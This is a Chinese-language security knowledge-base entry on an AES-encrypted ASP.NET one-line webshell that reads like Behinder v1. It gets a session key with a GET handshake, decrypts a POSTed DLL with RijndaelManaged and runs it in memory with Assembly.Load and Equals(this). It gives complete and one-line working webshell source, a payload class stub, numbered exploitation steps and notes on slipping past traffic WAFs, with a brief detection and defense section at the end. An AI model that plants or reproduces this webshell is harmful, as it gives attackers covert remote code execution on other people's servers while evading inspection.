---
id: web-dotnet-dynamic-session-key-aes-aspx-webshell-assembly-load
title: .NET 动态会话密钥 AES 加密一句话木马：GET 握手换 key，POST 密文 RijndaelManaged 解密后 Assembly.Load 加载 DLL 并 Equals(this) 进入 Payload
type: scenario
domain: web
path: web/dotnet
technique: dotnet-session-key-aes-aspx-webshell-assembly-load
tags:
- dotnet
- aspnet
- aspx
- webshell
- aes
- session
- assembly-load
- rijndael
- waf-bypass
- encrypted-traffic
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1428
  verified_at: '2026-12-20T14:48:00+08:00'
  notes: 已对照原文与截图核对：GET pass 时 Session.Add('key', Guid.NewGuid().ToString().Replace('-','').Substring(16)) 并 Response.Write(Session[0])；POST BinaryRead 后 RijndaelManaged().CreateDecryptor(key,key) 解密、Assembly.Load(decryptContent).CreateInstance('Payload').Equals(this)，完整版与一行版代码与原文逐字一致；Payload 重写 Equals 调 Process.Start('calc.exe')、常规 aspx 马被 reset 与新马 whoami 得 nt authority\network service 的截图一致。未实机复现。
url: /docs/web/dotnet/web-dotnet-dynamic-session-key-aes-aspx-webshell-assembly-load/
draft: false
kb_aliases:
- .NET 动态二进制加密一句话木马
- AES 加密 aspx 一句话木马
- aspx 会话密钥 webshell
- Assembly.Load 一句话木马
- Equals(this) Page 对象传递
- 冰蝎 v1 aspx 马
---

## 一句话结论

.NET 加密一句话木马：GET 带 `pass` 时 `Session.Add("key", Guid.NewGuid().ToString().Replace("-","").Substring(16))` 并把 16 字符 key 写回响应；POST 体是 AES 加密的 DLL 字节流，服务端 `Encoding.Default.GetBytes(Session[0])` 作 key（同时当 IV）用 `RijndaelManaged().CreateDecryptor(key,key)` 解密，再 `System.Reflection.Assembly.Load(decryptContent).CreateInstance("Payload").Equals(this)` 从内存加载程序集、实例化 Payload，并把当前 Page 对象（this）传给 Payload 重写的 `Equals`——payload 因此可操作 Request/Response/Session/Server，直接执行 `Process.Start` 等。流量侧 WAF 只看到一段随机二进制。

## 原理

- ASP.NET 的 `Assembly.Load(byte[])` 把内存里的字节数组当 COFF 程序集加载，`CreateInstance(typeName)` 实例化其中的类。经典 aspx 一句话靠 JScript.NET 的 `eval` 执行源码、流量有明文特征；改为「加密 POST 体 → 解密 → Assembly.Load」后传输层只有密文。
- 密钥：GET 参数 `pass` 存在时，`Guid.NewGuid().ToString().Replace("-","").Substring(16)` 生成 16 个 hex 字符（16 字节 ASCII = 128 位 key）写入 Session；`Response.Write(Session[0])` 回给客户端，以 session cookie 绑定。
- 解密：`Encoding.Default.GetBytes(Session[0])` 得 key 字节；`Request.BinaryRead(Request.ContentLength)` 取原始 body；`new RijndaelManaged().CreateDecryptor(key, key)`——key 同时作 IV；`TransformFinalBlock(content, 0, content.Length)` 得明文 DLL；`Assembly.Load(dll).CreateInstance("Payload")` 实例化。
- 进入 payload：调 `Equals(this)` 即调用 Payload 类重写的 `Equals(Object obj)`（只要 DLL 里 payload 重写 Equals 就可在此时执行）；传 `this`（当前 aspx 的 `System.Web.UI.Page` 对象）作 obj，Payload 内 `((System.Web.UI.Page)obj).Request` 即可拿 Request/Response/Session/Server——比 Java 版传 pageContext 更简单。
- 可紧写一行（三元 + 逗号表达式）；去掉加密的纯内存加载版更短：`Assembly.Load(Request.BinaryRead(ContentLength)).CreateInstance("U").Equals(this)`。
- 演示：常规 aspx 一句话用菜刀连接被防御系统 reset；新马用冰蝎 v1.0 客户端连接成功，`whoami` → `nt authority\network service`。

## 触发条件

- 目标为 IIS + ASP.NET（aspx 可执行），能写入/上传一个 aspx 文件；
- .NET Framework 默认支持 `Assembly.Load`、`RijndaelManaged`；
- 流量型 WAF 只按明文 webshell 特征检测；
- session 可用（默认）。

## 利用步骤

1. 写入 aspx 马（完整版或一行版）。
2. GET `shell.aspx?pass=1` → 响应体为 16 字符 key，同时拿到 Session cookie。
3. 编译 Payload：C# 类重写 `Equals(Object obj)`，里面执行任意 .NET 代码（如 `Process.Start("calc.exe")`）；用 key 做 AES（Rijndael，key 兼 IV）加密 DLL 字节流，带 cookie POST 到 `shell.aspx`。
4. 服务端从 Session 取 key → 解密 → `Assembly.Load` → `CreateInstance("Payload").Equals(this)` → 执行；回显/结果返回。
5. 配套客户端自动完成握手、取 key、加密发送与结果解密。

## PoC

```aspx
<%@ Page Language="C#" %>
<%
    if (Request["pass"]!=null)
    {
        Session.Add("key", Guid.NewGuid().ToString().Replace("-", "").Substring(16)); Response.Write(Session[0]); return;
    }
    byte[] key = Encoding.Default.GetBytes(Session[0] + "");
    byte[] content = Request.BinaryRead(Request.ContentLength);
    byte[] decryptContent = new System.Security.Cryptography.RijndaelManaged().CreateDecryptor(key, key).TransformFinalBlock(content, 0, content.Length);
    System.Reflection.Assembly.Load(decryptContent).CreateInstance("Payload").Equals(this);
%>
```

```aspx
<%@ Page Language="C#" %><%if (Request["pass"]!=null){ Session.Add("k", Guid.NewGuid().ToString().Replace("-", "").Substring(16)); Response.Write(Session[0]); return;}byte[] k = Encoding.Default.GetBytes(Session[0] + ""),c = Request.BinaryRead(Request.ContentLength);System.Reflection.Assembly.Load(new System.Security.Cryptography.RijndaelManaged().CreateDecryptor(k, k).TransformFinalBlock(c, 0, c.Length)).CreateInstance("U").Equals(this);%>
```

```csharp
// Payload.dll（编译后 AES 加密发送）
public class Payload
{
    public override bool Equals(Object obj)
    {
        System.Diagnostics.Process.Start("calc.exe");
        return true;
    }
}
```

## 变体与关联

- [[web-php-rce-encrypted-webshell-session-key-aes-variable-function]]（同系列 PHP 版：session 随机 key + openssl_decrypt + func|param 可变函数）
- [[web-dotnet-aspnet-webshell-compiled-assembly-evasion]]（同族 aspx 加密马：编译产物被 Temporary ASP.NET Files 查杀时的反射 + 变异 base64 免杀改写）
- [[web-dotnet-aspx-assembly-load-dll-tail-append-json-params]]（本系列 .NET 版的传参：DLL 尾部 `~~~~~~` + JSON）
- 边界：依赖 session；DLL 需与目标 .NET Framework 兼容；解密后执行的是已编译 DLL，可用 `CreateInstance("U").Equals(this)` 或自定义类名。

## 检测与防御

- 检测：aspx 出现 `Request.BinaryRead` + `RijndaelManaged`/`CreateDecryptor` + `Assembly.Load(...).CreateInstance(...)` 组合；首次访问后 `Temporary ASP.NET Files` 产物里的敏感调用。
- RASP/ETW 监控 `Assembly.Load` 与 `Process.Start`；上传目录禁止 ASPX 执行。
- 流量：对无参数名的高熵二进制 body 与「GET 短响应 16 字节 + 同会话 POST 密文」握手模式告警。
